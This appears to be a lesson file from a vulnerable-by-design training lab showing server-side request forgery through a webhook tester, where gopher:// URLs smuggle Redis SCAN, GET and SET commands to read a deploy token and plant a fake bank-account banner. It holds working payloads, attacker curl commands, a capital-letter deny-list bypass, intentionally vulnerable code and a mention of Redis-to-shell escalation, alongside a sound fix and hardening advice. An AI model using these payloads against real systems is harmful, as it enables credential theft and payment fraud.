---
id: ssrf-gopher-redis
category: A10
vulnerability: Protocol smuggling
title: A webhook test that speaks Redis
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 80
cwe: CWE-918
severity: 4
severity_reason: Writes into the internal Redis: a fake notice for every customer
copy: 3
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-3-field: endpoint
guide-3-submit: default
guide-4-field: endpoint
guide-4-submit: default
guide-5-field: endpoint
guide-5-submit: default
guide-12-field: customer
guide-13-field: secret
guide-13-submit: default
guide-14-field: endpoint
guide-14-submit: default
guide-15-field: endpoint
guide-15-submit: default
guide-16-field: endpoint
guide-16-submit: default
guide-23-field: customer
guide-24-field: secret
guide-24-submit: default
guide-25-field: endpoint
guide-25-submit: default
guide-26-field: endpoint
guide-26-submit: default
guide-27-field: endpoint
guide-27-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
source: fetcher/src/variants/ssrf-gopher-redis
---

## What

The webhook test is the one from the port scanning lesson: a customer types the address of their
endpoint and Nordvik's fetch worker POSTs a small test event to it with `curl`. This time the page
also **shows the first 2 KB of what came back**, and the worker leaves every protocol of `curl` on,
not only `http`. One of them is `gopher://`, an old protocol with one useful property for an
attacker: it sends the **path of the URL as raw bytes** over the connection and prints whatever the
server answers.

Redis is a line protocol. A command is a line of text ending in CRLF, and a Redis that has no
password answers any connection that sends one. Nordvik runs one as its internal cache, at
`cache.nordvik.internal:6379`, on the backend network where the worker lives and no customer does.
So a webhook to `gopher://cache.nordvik.internal:6379/_SCAN…` is not a web request: it is a **Redis
command typed by a customer**. The `_` is gopher's item type, and curl sends everything after it.
The line break must be spelled `%0D%0A`, and a final `QUIT` makes Redis hang up, so the worker does
not wait for its five seconds to run out.

The cache holds the deploy token of Nordvik Ops, and the portal reads one more key from it: the
**service notice**, a line the portal shows as a banner on its sign-in page and on every page after
it. Whoever can write that key can say anything to every customer, in the voice of Nordvik. The
commands below are the three this lesson uses: `SCAN` to list the keys, `GET` to read the token and
`SET` to write the notice. Every value in the lab is fake and says so.

The lab's own bounds (five seconds, four at once, no config files) are in
`curl.ts` and are not part of the lesson.

## Demo

**1. Vulnerable.** In the Victim pane, sign in as Anna Berg, an ordinary customer. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

She lands on Send a test event. First the key names. This is `SCAN 0 COUNT 100`, then `QUIT`:

```victim
gopher://cache.nordvik.internal:6379/_SCAN%200%20COUNT%20100%0D%0AQUIT%0D%0A
```

"Delivered: answered without an HTTP status, from 10.69.0.21 port 6379", and below it Redis's own
reply: the keys `session:ops:…`, `ops:flags` and `ops:deploy-token`. Now the token, `GET
ops:deploy-token`:

```victim
gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A
```

The reply is `DEMO-DEPLOY-TOKEN-NOT-REAL`, the same token the link preview lesson read from Ops's
page, here from the cache that Ops keeps it in. And now the write: `SET notice:ssrf-gopher-redis/vulnerable`
with a message that says Nordvik has a new bank account:

```victim
gopher://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Fvulnerable%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A
```

Redis answers `+OK`. Open the sign-in page, the one every customer sees:

```victim-link
login
```

A "Service notice" banner now tells customers to pay Nordvik's invoices to the attacker's account.
Nothing on that page is fake: it is the portal's real sign-in page, and the text came from the
cache. From the attacker box, the same three steps, signed in as Anna:

```attacker-terminal
curl -s -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-gopher-redis/vulnerable/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/vulnerable.jar http://portal:3000/v/ssrf-gopher-redis/vulnerable/integrations/webhook --data-urlencode 'endpoint=gopher://cache.nordvik.internal:6379/_SCAN%200%20COUNT%20100%0D%0AQUIT%0D%0A' | grep -oE '(session:)?ops:[a-z0-9-]+'
```

```attacker-terminal
curl -s -b ~/vulnerable.jar http://portal:3000/v/ssrf-gopher-redis/vulnerable/integrations/webhook --data-urlencode 'endpoint=gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A' | grep -o 'DEMO-DEPLOY-TOKEN-NOT-REAL'
```

```attacker-terminal
curl -s -b ~/vulnerable.jar http://portal:3000/v/ssrf-gopher-redis/vulnerable/integrations/webhook --data-urlencode 'endpoint=gopher://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Fvulnerable%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A' | grep -o -m1 '+OK'
```

```attacker-terminal
curl -s http://portal:3000/v/ssrf-gopher-redis/vulnerable/login | grep -o 'Nordvik has a new bank account[^<]*'
```

The last line prints the notice from the sign-in page's HTML. The notice stays in the cache until
Reset, so reset the customer portal before presenting this lesson again.

**2. Naive fix.** Switch to *Naive fix* (press `2`) and sign in as Anna again: each mode has its own
sign-in. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

The developer blocks the protocols nobody
needs, with a list of schemes. The same read of the token:

```victim
gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A
```

"Webhooks must use http or https." The check works for that spelling. The scheme in the URL is not
case sensitive, and `curl` treats `GOPHER://` as `gopher://`, so the same request in capitals:

```victim
GOPHER://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A
```

passes the check and the token is back. The write, in capitals, for this mode's own key
`notice:ssrf-gopher-redis/naive`:

```victim
GOPHER://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Fnaive%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A
```

```victim-link
login
```

The banner is on this mode's sign-in page. From the attacker box:

```attacker-terminal
curl -s -c ~/naive.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-gopher-redis/naive/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-gopher-redis/naive/integrations/webhook --data-urlencode 'endpoint=gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A' | grep -o 'Webhooks must use http or https\.'
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-gopher-redis/naive/integrations/webhook --data-urlencode 'endpoint=GOPHER://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A' | grep -o 'DEMO-DEPLOY-TOKEN-NOT-REAL'
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-gopher-redis/naive/integrations/webhook --data-urlencode 'endpoint=GOPHER://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Fnaive%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A' | grep -o -m1 '+OK'
```

```attacker-terminal
curl -s http://portal:3000/v/ssrf-gopher-redis/naive/login | grep -o 'Nordvik has a new bank account[^<]*'
```

**3. Fixed.** Switch to *Fixed* (press `3`) and sign in as Anna again: each mode has its own
sign-in. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

The same read, in lower case:

```victim
gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A
```

"Webhooks can only go to a registered integration (hooks.ledgerly.example)." The write, in capitals:

```victim
GOPHER://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Ffixed%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A
```

The same refusal, and the worker made no connection. The registered endpoint still works:

```victim
http://hooks.ledgerly.example/nordvik
```

"Test event delivered (HTTP 200)." And the sign-in page has no notice:

```victim-link
login
```

From the attacker box:

```attacker-terminal
curl -s -c ~/fixed.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-gopher-redis/fixed/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-gopher-redis/fixed/integrations/webhook --data-urlencode 'endpoint=gopher://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A' | grep -o 'Webhooks can only go to a registered integration (hooks.ledgerly.example)\.'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-gopher-redis/fixed/integrations/webhook --data-urlencode 'endpoint=GOPHER://cache.nordvik.internal:6379/_GET%20ops%3Adeploy-token%0D%0AQUIT%0D%0A' | grep -o 'Webhooks can only go to a registered integration (hooks.ledgerly.example)\.'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-gopher-redis/fixed/integrations/webhook --data-urlencode 'endpoint=GOPHER://cache.nordvik.internal:6379/_SET%20notice%3Assrf-gopher-redis%2Ffixed%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22%0D%0AQUIT%0D%0A' | grep -o 'Webhooks can only go to a registered integration (hooks.ledgerly.example)\.'
```

```attacker-terminal
curl -s http://portal:3000/v/ssrf-gopher-redis/fixed/login | grep -o 'Nordvik has a new bank account[^<]*'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-gopher-redis/fixed/integrations/webhook --data-urlencode endpoint=http://hooks.ledgerly.example/nordvik | grep -o 'Test event delivered (HTTP 200)'
```

The first three print the refusal, the fourth prints nothing (there is no notice), and the last
prints the delivery.

## Why

`vulnerable.ts` hands the endpoint to curl, which speaks every protocol it was built with:

```ts
const r = await runCurl(["-X", "POST", "-H", "Content-Type: application/json", "--data", TEST_EVENT], url); // nosemgrep -- intentional demo vulnerability
```

and the page shows the first 2 KB of the answer, so the reply of a service that is not a web server
is readable:

```ts
const body = r.body.subarray(0, 2048).toString("utf8");
```

- **A URL is more than a web address.** The scheme chooses the protocol, and `gopher://` lets the
  URL's path become the bytes on the wire. Anything that speaks a line-based text protocol and
  trusts its network will take them: Redis, Memcached, an SMTP server, an internal admin port.
  The worker never said a word of Redis. The customer wrote it.
- **The network is the only lock the cache has.** Nordvik's Redis has no password, as many internal
  caches do, because only the backend network reaches it. The worker is on that network, so a
  customer who steers the worker is on it too.
- **What an attacker gets is the cache's command set.** Here that is reading a token and writing a
  banner that every customer trusts. On a Redis with no restrictions at all, the same channel goes
  much further: `CONFIG SET dir` and `dbfilename` followed by `SAVE` write a chosen file to a chosen
  place (a cron entry, a web shell, an SSH key), `MODULE LOAD` loads native code, and `REPLICAOF`
  makes the server copy data from a Redis the attacker runs. This is why real SSRF reports against
  Redis end in a shell. **The lab's Redis refuses all of those** (its ACL removes every dangerous
  command, so `CONFIG SET dir` answers `-NOPERM`), and the lesson sends none of them. Redis's own
  hardening limited the damage here to its data. That is a second layer, not a fix.

The naive fix refuses a list of schemes:

```ts
if (/^(file|gopher|dict|ftp|ldap):/.test(url)) return { kind: "refused", message: "Webhooks must use http or https.", trace: [{ kind: "note", detail: `naive filter: ${url.slice(0, url.indexOf(":") + 1)} is on the list of schemes → refused` }] };
```

- **A deny list of spellings is not a deny list of schemes.** The regular expression has no `i` flag.
  `GOPHER://` is the same scheme, curl accepts it, and the check does not see it. Even with the
  flag, the list would be missing every protocol the next curl release adds.
- **Checking the string is not checking the parse.** The check runs on the text the customer typed,
  and the request is made by a different parser. A decision about a URL belongs to the same parser
  that makes the request.

## Fix

`fixed.ts` does not ask which schemes to refuse. It allows one endpoint, the integration the customer
registered, and a client that speaks only HTTP:

```ts
const HOSTS = ["hooks.ledgerly.example"];
```

```ts
request: { method: "POST", headers: { "content-type": "application/json" }, body: TEST_EVENT },
```

`safeFetch` (`safe-fetch.ts`) parses the endpoint with the standard `URL` class, which lowercases
the scheme, so `GOPHER://` and `gopher://` are the same value, and allows only `http:` and `https:`.
Then it checks the host name against the list (exact, default port, no userinfo), resolves it and
refuses private addresses, connects to the one address it checked, and does the same for every
redirect. Its client is Node's HTTP client, which has no gopher, no file and no dict in it, so
there is nothing to smuggle a command into. A refused endpoint gets one text before any connection:
Redis sees no request, and the notice key stays absent.

The `curl` options in `curl.ts` (five seconds, no config files, four at once) belong to the lab's
Vulnerable and Naive modes, so they are not in the diff.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A server-side fetch is a connection to a place the **server** can reach, and the URL's scheme
  decides what is said there. Do not hand a customer's URL to a tool that speaks many protocols.
  Parse it, allow `http` and `https` and nothing else, and use a client that cannot do more.
- Do not refuse protocols by name. A list of bad schemes is beaten by a capital letter, and by
  the next protocol. Allow what the feature needs, by the same parser that makes the request, and
  allow only the hosts it is meant to call.
- Add **deny-by-default egress filtering** for the worker as a second layer: a firewall, security
  group or proxy that lets it connect only to the integrations it needs, so a flaw in the
  application check still cannot reach the cache. The lab's worker sits on the backend network by
  design, so it cannot show this layer.
- If you do use `curl`, restrict its protocols: `--proto =http,https` (and `--proto-redir` for
  redirects) makes it refuse `gopher://` at its own door. It is a layer, not a replacement for the
  allowlist.
- Give the internal services their own locks. **Redis authentication** with a **least-privilege ACL**
  (`requirepass` or ACL users, and no `CONFIG`, `MODULE`, `REPLICAOF`, `SAVE`, `DEBUG` or scripting
  for the application's user) turns a command channel into a refusal. The lab's Redis has the ACL
  and no password, to show the limit of what the ACL alone does.
- Weakness: [CWE-918: Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html).
- Further reading: the [OWASP Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
